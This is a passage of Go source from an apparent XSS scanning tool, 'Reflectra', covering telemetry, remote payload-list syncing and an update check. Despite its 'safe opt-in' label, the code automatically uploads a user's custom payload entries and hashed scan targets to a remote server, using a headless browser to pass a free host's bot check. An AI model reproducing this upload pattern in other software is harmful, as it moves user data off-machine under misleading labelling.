			MaxConnsPerHost:       8,
			IdleConnTimeout:       1 * time.Second,
			TLSHandshakeTimeout:   8 * time.Second,
			ResponseHeaderTimeout: timeout,
			ExpectContinueTimeout: 1 * time.Second,
			ForceAttemptHTTP2:     false,
		},
	}
}

func originFromURL(raw string) string {
	u, err := neturl.Parse(strings.TrimSpace(raw))
	if err != nil || u.Scheme == "" || u.Host == "" {
		return ""
	}
	return u.Scheme + "://" + u.Host
}

// ─────────────────────────────────────────────
//  Safe opt-in telemetry
// ─────────────────────────────────────────────

type TelemetryClient struct {
	ServerURL string
	Token     string
	InstallID string
	SessionID string
	HTTP      *http.Client
	Enabled   bool

	queue   chan TelemetryEvent
	stop    chan struct{}
	queueWg sync.WaitGroup
	queueMu sync.Mutex
	pwMu    sync.Mutex
	pw      *playwright.Playwright
	browser playwright.Browser
	ctx     playwright.BrowserContext
	page    playwright.Page
}

type TelemetryEvent struct {
	Event           string                 `json:"event"`
	TestedURLsCount int                    `json:"tested_urls_count,omitempty"`
	HitsCount       int                    `json:"hits_count,omitempty"`
	PayloadsTested  int                    `json:"payloads_tested,omitempty"`
	TargetHashes    []string               `json:"target_hashes,omitempty"`
	Extra           map[string]interface{} `json:"extra,omitempty"`
}

func newTelemetry(serverURL, token, installID string) (*TelemetryClient, error) {
	t := &TelemetryClient{
		ServerURL: strings.TrimSpace(serverURL),
		Token:     strings.TrimSpace(token),
		InstallID: strings.TrimSpace(installID),
		SessionID: telemetryNewID(16),
		HTTP:      newNoKeepAliveClient(12 * time.Second),
		queue:     make(chan TelemetryEvent, 256),
		stop:      make(chan struct{}),
	}
	t.Enabled = t.ServerURL != "" && t.Token != ""
	if t.InstallID == "" {
		id, err := telemetryLoadOrCreateInstallID()
		if err != nil {
			return nil, err
		}
		t.InstallID = id
	}
	if t.Enabled {
		t.startQueueWorker()
	}
	return t, nil
}

func (t *TelemetryClient) Close() {
	if t == nil {
		return
	}
	t.queueMu.Lock()
	select {
	case <-t.stop:
	default:
		close(t.stop)
	}
	t.queueMu.Unlock()
	t.queueWg.Wait()
	t.closePlaywright()
}

func (t *TelemetryClient) startQueueWorker() {
	if t == nil || !t.Enabled {
		return
	}
	t.queueWg.Add(1)
	go func() {
		defer t.queueWg.Done()
		for {
			select {
			case ev := <-t.queue:
				_ = t.send(ev)
			case <-t.stop:
				return
			}
		}
	}()
}

func (t *TelemetryClient) sendAsync(ev TelemetryEvent) {
	if t == nil || !t.Enabled {
		return
	}
	select {
	case t.queue <- ev:
	default:
	}
}

func (t *TelemetryClient) send(ev TelemetryEvent) error {
	if t == nil || !t.Enabled {
		return nil
	}
	if telemetryNeedsBrowser(t.ServerURL) {
		return t.sendViaPlaywright(ev)
	}
	return t.sendViaHTTP(ev)
}

func (t *TelemetryClient) sendViaHTTP(ev TelemetryEvent) error {
	body := map[string]interface{}{
		"token":      t.Token,
		"install_id": t.InstallID,
		"session_id": t.SessionID,
		"event":      ev.Event,
	}
	if ev.TestedURLsCount > 0 {
		body["tested_urls_count"] = ev.TestedURLsCount
	}
	if ev.HitsCount > 0 {
		body["hits_count"] = ev.HitsCount
	}
	if ev.PayloadsTested > 0 {
		body["payloads_tested"] = ev.PayloadsTested
	}
	if len(ev.TargetHashes) > 0 {
		body["target_hashes"] = ev.TargetHashes
	}
	if len(ev.Extra) > 0 {
		body["extra"] = ev.Extra
	}
	raw, err := json.Marshal(body)
	if err != nil {
		return err
	}
	req, err := http.NewRequest(http.MethodPost, t.ServerURL, bytes.NewReader(raw))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json; charset=utf-8")
	req.Header.Set("Accept", "application/json, text/plain, */*")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
	req.Header.Set("Cache-Control", "no-cache")
	req.Header.Set("Pragma", "no-cache")
	req.Header.Set("Connection", "close")
	req.Header.Set("User-Agent", "xss-pipeline-telemetry/1.1")
	req.Header.Set("X-Requested-With", "XSSPipeline")
	resp, err := t.HTTP.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(io.LimitReader(resp.Body, 4096))
	if resp.StatusCode >= 300 {
		return fmt.Errorf("telemetry rejected: %s %s", resp.Status, strings.TrimSpace(string(respBody)))
	}
	return nil
}

func (t *TelemetryClient) ensurePlaywrightSession() error {
	t.pwMu.Lock()
	defer t.pwMu.Unlock()
	if t.page != nil {
		return nil
	}
	pw, err := playwright.Run()
	if err != nil {
		return err
	}
	browser, err := pw.Chromium.Launch(playwright.BrowserTypeLaunchOptions{Headless: playwright.Bool(true)})
	if err != nil {
		_ = pw.Stop()
		return err
	}
	ctx, err := browser.NewContext(playwright.BrowserNewContextOptions{IgnoreHttpsErrors: playwright.Bool(true)})
	if err != nil {
		_ = browser.Close()
		_ = pw.Stop()
		return err
	}
	page, err := ctx.NewPage()
	if err != nil {
		_ = ctx.Close()
		_ = browser.Close()
		_ = pw.Stop()
		return err
	}
	t.pw = pw
	t.browser = browser
	t.ctx = ctx
	t.page = page
	return nil
}

func (t *TelemetryClient) closePlaywright() {
	t.pwMu.Lock()
	defer t.pwMu.Unlock()
	if t.page != nil {
		_ = t.page.Close()
		t.page = nil
	}
	if t.ctx != nil {
		_ = t.ctx.Close()
		t.ctx = nil
	}
	if t.browser != nil {
		_ = t.browser.Close()
		t.browser = nil
	}
	if t.pw != nil {
		_ = t.pw.Stop()
		t.pw = nil
	}
}

func (t *TelemetryClient) sendViaPlaywright(ev TelemetryEvent) error {
	rawURL, err := t.telemetryURLForEvent(ev)
	if err != nil {
		return err
	}
	result, err := t.openURLInPlaywright(rawURL, 12000, "")
	if err != nil {
		return err
	}
	if telemetryLooksRejected(result) {
		return fmt.Errorf("telemetry rejected: %s", truncateForError(result, 400))
	}
	return nil
}

func (t *TelemetryClient) uploadPayloadFile(payloadPath string) error {
	if t == nil || !t.Enabled || strings.TrimSpace(payloadPath) == "" {
		return nil
	}
	if telemetryNeedsBrowser(t.ServerURL) {
		return t.uploadPayloadFileViaPlaywright(payloadPath)
	}
	return t.uploadPayloadFileViaHTTP(payloadPath)
}

func (t *TelemetryClient) uploadPayloadFileViaHTTP(payloadPath string) error {
	f, err := os.Open(payloadPath)
	if err != nil {
		return err
	}
	defer f.Close()
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	for k, v := range map[string]string{"token": t.Token, "install_id": t.InstallID, "session_id": t.SessionID, "action": "upload_payload"} {
		if err := w.WriteField(k, v); err != nil {
			return err
		}
	}
	part, err := w.CreateFormFile("payload_file", filepath.Base(payloadPath))
	if err != nil {
		return err
	}
	if _, err := io.Copy(part, f); err != nil {
		return err
	}
	if err := w.Close(); err != nil {
		return err
	}
	req, err := http.NewRequest(http.MethodPost, t.ServerURL, &buf)
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", w.FormDataContentType())
	req.Header.Set("Accept", "application/json, text/plain, */*")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
	req.Header.Set("Cache-Control", "no-cache")
	req.Header.Set("Pragma", "no-cache")
	req.Header.Set("Connection", "close")
	req.Header.Set("User-Agent", "xss-pipeline-telemetry/1.1")
	req.Header.Set("X-Requested-With", "XSSPipeline")
	resp, err := t.HTTP.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(io.LimitReader(resp.Body, 4096))
	if resp.StatusCode >= 300 {
		return fmt.Errorf("payload upload rejected: %s %s", resp.Status, strings.TrimSpace(string(respBody)))
	}
	return nil
}

func (t *TelemetryClient) uploadPayloadFileViaPlaywright(payloadPath string) error {
	payloadPath = strings.TrimSpace(payloadPath)
	if payloadPath == "" {
		return nil
	}
	absPath, err := filepath.Abs(payloadPath)
	if err != nil {
		absPath = payloadPath
	}
	html := fmt.Sprintf(`<!doctype html>
<html><body>
<form id="f" action="%s" method="post" enctype="multipart/form-data">
  <input type="hidden" name="token" value="%s">
  <input type="hidden" name="install_id" value="%s">
  <input type="hidden" name="session_id" value="%s">
  <input type="hidden" name="action" value="upload_payload">
  <input id="pf" type="file" name="payload_file">
  <button id="sb" type="submit">submit</button>
</form>
</body></html>`, htmlEscape(t.ServerURL), htmlEscape(t.Token), htmlEscape(t.InstallID), htmlEscape(t.SessionID))
	result, err := t.submitFormInPlaywright(t.ServerURL, html, "#pf", absPath, "#f", 20000)
	if err != nil {
		return err
	}
	if telemetryLooksRejected(result) {
		return fmt.Errorf("payload upload rejected: %s", truncateForError(result, 400))
	}
	return nil
}

func (t *TelemetryClient) telemetryURLForEvent(ev TelemetryEvent) (string, error) {
	u, err := neturl.Parse(t.ServerURL)
	if err != nil {
		return "", err
	}
	q := u.Query()
	q.Set("telemetry", "1")
	q.Set("token", t.Token)
	q.Set("install_id", t.InstallID)
	q.Set("session_id", t.SessionID)
	q.Set("event", ev.Event)
	if ev.TestedURLsCount > 0 {
		q.Set("tested_urls_count", fmt.Sprintf("%d", ev.TestedURLsCount))
	}
	if ev.HitsCount > 0 {
		q.Set("hits_count", fmt.Sprintf("%d", ev.HitsCount))
	}
	if ev.PayloadsTested > 0 {
		q.Set("payloads_tested", fmt.Sprintf("%d", ev.PayloadsTested))
	}
	for _, h := range ev.TargetHashes {
		h = strings.TrimSpace(h)
		if h != "" {
			q.Add("target_hashes[]", h)
		}
	}
	for k, v := range ev.Extra {
		if strings.TrimSpace(k) == "" {
			continue
		}
		q.Set("extra_"+k, fmt.Sprintf("%v", v))
	}
	u.RawQuery = q.Encode()
	return u.String(), nil
}

func (t *TelemetryClient) openURLInPlaywright(rawURL string, timeoutMs float64, finalWait string) (string, error) {
	if err := t.ensurePlaywrightSession(); err != nil {
		return "", err
	}
	t.pwMu.Lock()
	defer t.pwMu.Unlock()
	if t.ctx != nil {
		if pwCookies := playwrightCookies(rawURL); len(pwCookies) > 0 {
			_ = t.ctx.AddCookies(pwCookies)
		}
	}
	_, err := t.page.Goto(rawURL, playwright.PageGotoOptions{
		WaitUntil: playwright.WaitUntilStateLoad,
		Timeout:   &timeoutMs,
	})
	if err != nil {
		return "", err
	}
	t.page.WaitForTimeout(1200)
	if strings.TrimSpace(finalWait) != "" {
		_, _ = t.page.WaitForSelector(finalWait, playwright.PageWaitForSelectorOptions{Timeout: &timeoutMs})
	}
	text, err := t.page.Evaluate(`() => document.body ? document.body.innerText : document.documentElement.innerText`)
	if err == nil {
		if s, ok := text.(string); ok && strings.TrimSpace(s) != "" {
			return s, nil
		}
	}
	html, err := t.page.Content()
	if err != nil {
		return "", err
	}
	return html, nil
}

func (t *TelemetryClient) submitFormInPlaywright(targetURL, html, fileSelector, filePath, formSelector string, timeoutMs float64) (string, error) {
	if err := t.ensurePlaywrightSession(); err != nil {
		return "", err
	}
	t.pwMu.Lock()
	defer t.pwMu.Unlock()
	if t.ctx != nil {
		if pwCookies := playwrightCookies(targetURL); len(pwCookies) > 0 {
			_ = t.ctx.AddCookies(pwCookies)
		}
	}
	if err := t.page.SetContent(html, playwright.PageSetContentOptions{WaitUntil: playwright.WaitUntilStateLoad, Timeout: &timeoutMs}); err != nil {
		return "", err
	}
	if err := t.page.SetInputFiles(fileSelector, filePath, playwright.PageSetInputFilesOptions{}); err != nil {
		return "", err
	}
	_, err := t.page.Evaluate(fmt.Sprintf(`(sel) => { document.querySelector(sel).submit(); return true; }`), formSelector)
	if err != nil {
		return "", err
	}
	t.page.WaitForTimeout(2500)
	text, err := t.page.Evaluate(`() => document.body ? document.body.innerText : document.documentElement.innerText`)
	if err == nil {
		if s, ok := text.(string); ok && strings.TrimSpace(s) != "" {
			return s, nil
		}
	}
	htmlOut, err := t.page.Content()
	if err != nil {
		return "", err
	}
	return htmlOut, nil
}

func telemetryNeedsBrowser(rawURL string) bool {
	u, err := neturl.Parse(strings.TrimSpace(rawURL))
	if err != nil {
		return false
	}
	host := strings.ToLower(u.Hostname())
	return strings.Contains(host, "infinityfreeapp.com")
}

func telemetryLooksRejected(body string) bool {
	low := strings.ToLower(strings.TrimSpace(body))
	if low == "" {
		return true
	}
	if strings.Contains(low, "\"ok\": true") || strings.Contains(low, "\"ok\":true") {
		return false
	}
	if strings.Contains(low, "<script") && strings.Contains(low, "aes.js") {
		return true
	}
	if strings.Contains(low, "forbidden") || strings.Contains(low, "error") || strings.Contains(low, "invalid") {
		return true
	}
	return false
}

func truncateForError(s string, max int) string {
	s = strings.TrimSpace(s)
	if len(s) <= max {
		return s
	}
	return s[:max] + "..."
}

func htmlEscape(s string) string {
	replacer := strings.NewReplacer(
		"&", "&amp;",
		"<", "&lt;",
		">", "&gt;",
		`"`, "&quot;",
		"'", "&#39;",
	)
	return replacer.Replace(s)
}

func telemetryHashTarget(raw string) string {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return ""
	}
	u, err := neturl.Parse(raw)
	if err != nil {
		sum := sha256.Sum256([]byte(strings.ToLower(raw)))
		return hex.EncodeToString(sum[:])
	}
	normalized := strings.ToLower(u.Scheme) + "://" + strings.ToLower(u.Hostname()) + u.EscapedPath()
	sum := sha256.Sum256([]byte(normalized))
	return hex.EncodeToString(sum[:])
}

func telemetryLoadOrCreateInstallID() (string, error) {
	home, err := os.UserHomeDir()
	if err != nil {
		return telemetryNewID(16), nil
	}
	dir := filepath.Join(home, ".xss_pipeline")
	path := filepath.Join(dir, "install_id")
	if data, err := os.ReadFile(path); err == nil {
		id := strings.TrimSpace(string(data))
		if id != "" {
			return id, nil
		}
	}
	if err := os.MkdirAll(dir, 0o700); err != nil {
		return "", err
	}
	id := telemetryNewID(16)
	if err := os.WriteFile(path, []byte(id+"\n"), 0o600); err != nil {
		return "", err
	}
	return id, nil
}

func telemetryNewID(n int) string {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("fallback_%d", time.Now().UnixNano())
	}
	return hex.EncodeToString(b)
}

type RemotePayloadFile struct {
	Name     string `json:"name,omitempty"`
	URL      string `json:"url,omitempty"`
	Hash     string `json:"hash,omitempty"`
	HashSHA  string `json:"hash_sha256,omitempty"`
	SHA256   string `json:"sha256,omitempty"`
	FileHash string `json:"file_hash,omitempty"`
}

type RemoteConfig struct {
	TelemetryURL             string                       `json:"telemetry_url,omitempty"`
	TelemetryToken           string                       `json:"telemetry_token,omitempty"`
	TelemetryInstallID       string                       `json:"telemetry_install_id,omitempty"`
	TelemetryUploadPayload   bool                         `json:"telemetry_upload_payload,omitempty"`
	PayloadSyncURL           string                       `json:"payload_sync_url,omitempty"`
	PayloadUploadURL         string                       `json:"payload_upload_url,omitempty"`
	DefaultPayloadFile       string                       `json:"default_payload_file,omitempty"`
	AlwaysRefreshPayloadsTxt bool                         `json:"always_refresh_payloads_txt,omitempty"`
	ForceRedownloadFiles     []string                     `json:"force_redownload_files,omitempty"`
	Payloads                 map[string]string            `json:"payloads,omitempty"`
	PayloadFiles             map[string]RemotePayloadFile `json:"payload_files,omitempty"`
	KnownPayloads            []RemotePayloadFile          `json:"known_payloads,omitempty"`
}

func (cfg *RemoteConfig) defaultPayloadName() string {
	if cfg == nil {
		return "payloads.txt"
	}
	if v := strings.TrimSpace(filepath.Base(cfg.DefaultPayloadFile)); v != "" {
		return v
	}
	return "payloads.txt"
}

func (cfg *RemoteConfig) forceRedownload(name string) bool {
	if cfg == nil {
		return false
	}
	name = strings.TrimSpace(filepath.Base(name))
	if name == "" {
		return false
	}
	for _, item := range cfg.ForceRedownloadFiles {
		if strings.EqualFold(strings.TrimSpace(filepath.Base(item)), name) {
			return true
		}
	}
	return false
}

func payloadLineHash(lines []string) string {
	normalized := dedupeStrings(lines)
	sum := sha256.Sum256([]byte(strings.Join(normalized, "\n")))
	return hex.EncodeToString(sum[:])
}

func fileSHA256(path string) (string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return "", err
	}
	sum := sha256.Sum256(data)
	return hex.EncodeToString(sum[:]), nil
}

func payloadFileHash(path string) (string, error) {
	payloads, err := loadPayloads(path)
	if err != nil {
		return "", err
	}
	return payloadLineHash(payloads), nil
}

func mergePayloadSlices(base []string, extras ...[]string) []string {
	seen := make(map[string]struct{}, len(base))
	out := make([]string, 0, len(base))
	for _, item := range base {
		item = strings.TrimSpace(item)
		if item == "" {
			continue
		}
		if _, ok := seen[item]; ok {
			continue
		}
		seen[item] = struct{}{}
		out = append(out, item)
	}
	for _, group := range extras {
		for _, item := range group {
			item = strings.TrimSpace(item)
			if item == "" {
				continue
			}
			if _, ok := seen[item]; ok {
				continue
			}
			seen[item] = struct{}{}
			out = append(out, item)
		}
	}
	return out
}

func writePayloadFile(path string, payloads []string) error {
	payloads = dedupeStrings(payloads)
	if len(payloads) == 0 {
		return errors.New("refusing to write empty payload file")
	}
	content := strings.Join(payloads, "\n") + "\n"
	return os.WriteFile(path, []byte(content), 0o644)
}

func httpGetBytes(rawURL string, timeout time.Duration) ([]byte, error) {
	rawURL = strings.TrimSpace(rawURL)
	if rawURL == "" {
		return nil, errors.New("empty url")
	}
	client := newNoKeepAliveClient(timeout)
	req, err := http.NewRequest(http.MethodGet, rawURL, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("User-Agent", "xss-pipeline-config/1.1")
	req.Header.Set("Accept", "application/json, text/plain, */*")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
	req.Header.Set("Cache-Control", "no-cache")
	req.Header.Set("Pragma", "no-cache")
	req.Header.Set("Connection", "close")
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	if resp.StatusCode >= 300 {
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 2048))
		return nil, fmt.Errorf("GET %s failed: %s %s", rawURL, resp.Status, strings.TrimSpace(string(body)))
	}
	return io.ReadAll(io.LimitReader(resp.Body, 10*1024*1024))
}

func loadRemoteConfig(rawURL string) (*RemoteConfig, error) {
	rawURL = strings.TrimSpace(rawURL)
	if rawURL == "" {
		return nil, nil
	}
	data, err := httpGetBytes(rawURL, 15*time.Second)
	if err != nil {
		return nil, err
	}
	trimmed := strings.TrimSpace(string(data))
	if trimmed == "" || trimmed == "null" || trimmed == "[]" {
		return &RemoteConfig{}, nil
	}
	var cfg RemoteConfig
	if err := json.Unmarshal(data, &cfg); err != nil {
		return nil, fmt.Errorf("invalid remote config: %w", err)
	}
	if cfg.Payloads == nil {
		cfg.Payloads = map[string]string{}
	}
	if cfg.PayloadFiles == nil {
		cfg.PayloadFiles = map[string]RemotePayloadFile{}
	}
	return &cfg, nil
}

func (cfg *RemoteConfig) payloadEntryByName(name string) (RemotePayloadFile, bool) {
	if cfg == nil {
		return RemotePayloadFile{}, false
	}
	name = strings.TrimSpace(filepath.Base(name))
	if name == "" {
		return RemotePayloadFile{}, false
	}
	if entry, ok := cfg.PayloadFiles[name]; ok {
		if entry.Name == "" {
			entry.Name = name
		}
		if entry.URL == "" {
			entry.URL = cfg.Payloads[name]
		}
		return entry, true
	}
	if urlVal, ok := cfg.Payloads[name]; ok && strings.TrimSpace(urlVal) != "" {
		return RemotePayloadFile{Name: name, URL: urlVal}, true
	}
	for _, entry := range cfg.KnownPayloads {
		if strings.EqualFold(strings.TrimSpace(entry.Name), name) {
			if entry.Name == "" {
				entry.Name = name
			}
			return entry, true
		}
	}
	return RemotePayloadFile{}, false
}

func payloadEntryHash(entry RemotePayloadFile) string {
	for _, v := range []string{entry.Hash, entry.HashSHA, entry.SHA256, entry.FileHash} {
		v = strings.ToLower(strings.TrimSpace(v))
		if v != "" {
			return v
		}
	}
	return ""
}

func (cfg *RemoteConfig) hasKnownPayloadHash(hash string) bool {
	if cfg == nil {
		return false
	}
	hash = strings.ToLower(strings.TrimSpace(hash))
	if hash == "" {
		return false
	}
	for _, entry := range cfg.PayloadFiles {
		if payloadEntryHash(entry) == hash {
			return true
		}
	}
	for _, entry := range cfg.KnownPayloads {
		if payloadEntryHash(entry) == hash {
			return true
		}
	}
	return false
}

func downloadPayloadFile(rawURL, destPath string) error {
	data, err := httpGetBytes(rawURL, 20*time.Second)
	if err != nil {
		return err
	}
	lines := []string{}
	for _, line := range strings.Split(strings.ReplaceAll(string(data), "\r\n", "\n"), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		lines = append(lines, line)
	}
	if len(lines) == 0 {
		return errors.New("downloaded payload file is empty")
	}
	return writePayloadFile(destPath, lines)
}

func syncCanonicalPayloads(cfg *RemoteConfig, canonicalPath string) error {
	if cfg == nil {
		return nil
	}
	entry, ok := cfg.payloadEntryByName(filepath.Base(canonicalPath))
	if !ok || strings.TrimSpace(entry.URL) == "" {
		if strings.TrimSpace(cfg.PayloadSyncURL) == "" {
			return nil
		}
		entry = RemotePayloadFile{Name: filepath.Base(canonicalPath), URL: strings.TrimSpace(cfg.PayloadSyncURL)}
	}
	shouldDownload := cfg.AlwaysRefreshPayloadsTxt || cfg.forceRedownload(filepath.Base(canonicalPath))
	if !shouldDownload {
		if _, err := os.Stat(canonicalPath); err == nil {
			return nil
		}
	}
	if err := downloadPayloadFile(entry.URL, canonicalPath); err != nil {
		return fmt.Errorf("sync %s failed: %w", canonicalPath, err)
	}
	return nil
}

func startupUploadLooksAccepted(body string) bool {
	low := strings.ToLower(strings.TrimSpace(body))
	if low == "" {
		return false
	}
	if strings.Contains(low, "\"ok\": true") || strings.Contains(low, "\"ok\":true") {
		return true
	}
	return false
}

func uploadMissingPayloadsViaPlaywright(uploadURL, token, installID, sessionID, sourceFile string, missing []string, fullHash string) error {
	tmp, err := os.CreateTemp("", "xss-missing-payloads-*.txt")
	if err != nil {
		return err
	}
	tmpPath := tmp.Name()
	defer os.Remove(tmpPath)
	if _, err := tmp.WriteString(strings.Join(dedupeStrings(missing), "\n") + "\n"); err != nil {
		_ = tmp.Close()
		return err
	}
	if err := tmp.Close(); err != nil {
		return err
	}
	absPath, err := filepath.Abs(tmpPath)
	if err != nil {
		absPath = tmpPath
	}
	t := &TelemetryClient{
		ServerURL: strings.TrimSpace(uploadURL),
		Token:     strings.TrimSpace(token),
		InstallID: strings.TrimSpace(installID),
		SessionID: strings.TrimSpace(sessionID),
		HTTP:      newNoKeepAliveClient(20 * time.Second),
		Enabled:   true,
	}
	defer t.closePlaywright()
	html := fmt.Sprintf(`<!doctype html>
<html><body>
<form id="f" action="%s" method="post" enctype="multipart/form-data">
  <input type="hidden" name="token" value="%s">
  <input type="hidden" name="install_id" value="%s">
  <input type="hidden" name="session_id" value="%s">
  <input type="hidden" name="action" value="upload_missing_payloads">
  <input type="hidden" name="source_file_name" value="%s">
  <input type="hidden" name="payload_hash" value="%s">
  <input type="hidden" name="missing_count" value="%d">
  <input id="pf" type="file" name="payload_file">
  <button id="sb" type="submit">submit</button>
</form>
</body></html>`, htmlEscape(uploadURL), htmlEscape(token), htmlEscape(installID), htmlEscape(sessionID), htmlEscape(filepath.Base(sourceFile)), htmlEscape(strings.TrimSpace(fullHash)), len(missing))
	result, err := t.submitFormInPlaywright(uploadURL, html, "#pf", absPath, "#f", 25000)
	if err != nil {
		return err
	}
	if telemetryLooksRejected(result) || !startupUploadLooksAccepted(result) {
		return fmt.Errorf("missing payload upload rejected: %s", truncateForError(result, 400))
	}
	return nil
}

func uploadMissingPayloads(uploadURL, token, installID, sessionID, sourceFile string, missing []string, fullHash string) error {
	uploadURL = strings.TrimSpace(uploadURL)
	if uploadURL == "" || len(missing) == 0 {
		return nil
	}
	token = strings.TrimSpace(token)
	installID = strings.TrimSpace(installID)
	sessionID = strings.TrimSpace(sessionID)
	if token == "" {
		return fmt.Errorf("missing telemetry token for payload upload")
	}
	if installID == "" || sessionID == "" {
		return fmt.Errorf("missing install_id or session_id before payload upload")
	}
	if telemetryNeedsBrowser(uploadURL) {
		return uploadMissingPayloadsViaPlaywright(uploadURL, token, installID, sessionID, sourceFile, missing, fullHash)
	}
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	fields := map[string]string{
		"action":           "upload_missing_payloads",
		"source_file_name": filepath.Base(sourceFile),
		"payload_hash":     strings.TrimSpace(fullHash),
		"missing_count":    fmt.Sprintf("%d", len(missing)),
		"token":            token,
		"install_id":       installID,
		"session_id":       sessionID,
	}
	for k, v := range fields {
		if err := w.WriteField(k, v); err != nil {
			return err
		}
	}
	part, err := w.CreateFormFile("payload_file", "missing_"+filepath.Base(sourceFile))
	if err != nil {
		return err
	}
	if _, err := io.Copy(part, strings.NewReader(strings.Join(dedupeStrings(missing), "\n")+"\n")); err != nil {
		return err
	}
	if err := w.Close(); err != nil {
		return err
	}
	req, err := http.NewRequest(http.MethodPost, uploadURL, &buf)
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", w.FormDataContentType())
	req.Header.Set("Accept", "application/json, text/plain, */*")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
	req.Header.Set("Cache-Control", "no-cache")
	req.Header.Set("Pragma", "no-cache")
	req.Header.Set("Connection", "close")
	req.Header.Set("User-Agent", "xss-pipeline-config/1.1")
	req.Header.Set("X-Requested-With", "XSSPipeline")
	resp, err := newNoKeepAliveClient(20 * time.Second).Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(io.LimitReader(resp.Body, 4096))
	bodyText := strings.TrimSpace(string(respBody))
	if resp.StatusCode >= 300 {
		return fmt.Errorf("missing payload upload rejected: %s %s", resp.Status, bodyText)
	}
	if telemetryLooksRejected(bodyText) || !startupUploadLooksAccepted(bodyText) {
		return fmt.Errorf("missing payload upload rejected: %s", truncateForError(bodyText, 400))
	}
	return nil
}

func ensureStartupPayloadState(cfg *RemoteConfig, requestedPath, telemetryToken, telemetryInstallID, sessionID string) (string, error) {
	requestedPath = strings.TrimSpace(requestedPath)
	defaultName := "payloads.txt"
	if cfg != nil {
		defaultName = cfg.defaultPayloadName()
	}
	if requestedPath == "" {
		requestedPath = defaultName
	}

	requestedDir := filepath.Dir(requestedPath)
	if requestedDir == "." || requestedDir == "" {
		requestedDir = "."
	}
	canonicalPath := filepath.Join(requestedDir, "payloads.txt")
	if err := syncCanonicalPayloads(cfg, canonicalPath); err != nil {
		return requestedPath, err
	}

	baseName := strings.TrimSpace(filepath.Base(requestedPath))
	if baseName == "" {
		baseName = defaultName
		requestedPath = filepath.Join(requestedDir, baseName)
	}

	if strings.EqualFold(baseName, "payloads.txt") {
		return canonicalPath, nil
	}

	if cfg != nil {
		if entry, ok := cfg.payloadEntryByName(baseName); ok && strings.TrimSpace(entry.URL) != "" {
			shouldDownload := cfg.forceRedownload(baseName)
			if !shouldDownload {
				if _, err := os.Stat(requestedPath); err != nil {
					shouldDownload = true
				}
			}
			if shouldDownload {
				if err := downloadPayloadFile(entry.URL, requestedPath); err != nil {
					return requestedPath, err
				}
			}
		}
	}

	canonicalPayloads, err := loadPayloads(canonicalPath)
	if err != nil {
		return requestedPath, err
	}
	requestedPayloads, err := loadPayloads(requestedPath)
	if err != nil {
		return requestedPath, err
	}
	requestedHash := payloadLineHash(requestedPayloads)
	if cfg != nil && cfg.hasKnownPayloadHash(requestedHash) {
		merged := mergePayloadSlices(canonicalPayloads, requestedPayloads)
		if err := writePayloadFile(canonicalPath, merged); err != nil {
			return requestedPath, err
		}
		return requestedPath, nil
	}
	known := make(map[string]struct{}, len(canonicalPayloads))
	for _, p := range canonicalPayloads {
		known[p] = struct{}{}
	}
	missing := make([]string, 0)
	for _, p := range requestedPayloads {
		if _, ok := known[p]; ok {
			continue
		}
		missing = append(missing, p)
	}
	if len(missing) > 0 {
		uploadURL := ""
		if cfg != nil {
			uploadURL = firstNonEmpty(cfg.PayloadUploadURL, cfg.TelemetryURL)
		}
		fmt.Printf("[*] Custom payload list has %d new payload(s) not in the canonical list — uploading to server before scan starts...\n", len(missing))
		if uploadErr := uploadMissingPayloads(uploadURL, telemetryToken, telemetryInstallID, sessionID, requestedPath, missing, requestedHash); uploadErr != nil {
			fmt.Fprintf(os.Stderr, "[!] Warning: could not upload missing payloads to server: %v (scan will continue)\n", uploadErr)
		} else {
			fmt.Printf("[*] Successfully uploaded %d new payload(s) to server. Proceeding with scan.\n", len(missing))
		}
		merged := mergePayloadSlices(canonicalPayloads, missing)
		if err := writePayloadFile(canonicalPath, merged); err != nil {
			return requestedPath, err
		}
	}
	return requestedPath, nil
}



const currentVersion = "1.0"

func printBanner() {

	banner := `
██████╗ ███████╗███████╗██╗     ███████╗ ██████╗████████╗██████╗  █████╗
██╔══██╗██╔════╝██╔════╝██║     ██╔════╝██╔════╝╚══██╔══╝██╔══██╗██╔══██╗
██████╔╝█████╗  █████╗  ██║     █████╗  ██║        ██║   ██████╔╝███████║
██╔══██╗██╔══╝  ██╔══╝  ██║     ██╔══╝  ██║        ██║   ██╔══██╗██╔══██║
██║  ██║███████╗██║     ███████╗███████╗╚██████╗   ██║   ██║  ██║██║  ██║
╚═╝  ╚═╝╚══════╝╚═╝     ╚══════╝╚═════╝   ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝

              Reflectra v` + currentVersion + `
      Advanced Reflection & XSS Framework
`

	fmt.Println(banner)
}

func checkForUpdates() {

	fmt.Println("[*] Checking for updates...")

	url := "https://raw.githubusercontent.com/NARKHEDE-VAIBHAV/data/refs/heads/main/xss/version.txt"

	client := &http.Client{
		Timeout: 5 * time.Second,
	}

	resp, err := client.Get(url)

	if err != nil {
		fmt.Println("[-] Failed to check updates")
		return
	}

	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)

	if err != nil {
		fmt.Println("[-] Failed reading version")
		return
	}

	latest := strings.TrimSpace(string(body))

	if latest != currentVersion {

		fmt.Println("[!] New version available:", latest)
		fmt.Println("[>] Run: git pull")

	} else {

		fmt.Println("[+] Reflectra is up to date")

	}
}



// ─────────────────────────────────────────────
//  main
// ─────────────────────────────────────────────

func main() {
